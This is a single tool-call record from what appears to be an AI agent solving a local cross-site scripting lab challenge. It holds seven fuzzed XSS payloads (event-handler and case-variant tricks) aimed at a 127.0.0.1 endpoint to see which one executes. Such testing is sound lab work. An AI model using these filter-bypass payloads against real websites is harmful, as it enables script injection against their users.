# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试多种可自动触发的事件处理器与大小写变体，找出真正执行的载荷","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"content-type":"application/x-www-form-urlencoded","form":{"solution":"{{params(p)}}"},"fuzztag":true,"max-body-size":1600,"max-requests":10,"method":"POST","timeout":25,"url":"http://127.0.0.1:32913/xss25","variables":{"p":["\u003cinput autofocus onfocus=alert(\"XSS\")\u003e","\u003cmarquee onstart=alert(\"XSS\")\u003e","\u003csvg\u003e\u003canimate onbegin=alert(\"XSS\") attributeName=x dur=1s\u003e","\u003cbody onpageshow=alert(\"XSS\")\u003e","\u003cScRiPt\u003ealert(\"XSS\")\u003c/ScRiPt\u003e","\u003cSCRIPT\u003ealert(\"XSS\")\u003c/SCRIPT\u003e","\u003csvg\u003e\u003cset attributeName=x onbegin=alert(\"XSS\")\u003e"]}},"identifier":"probe_event_handlers"}
```

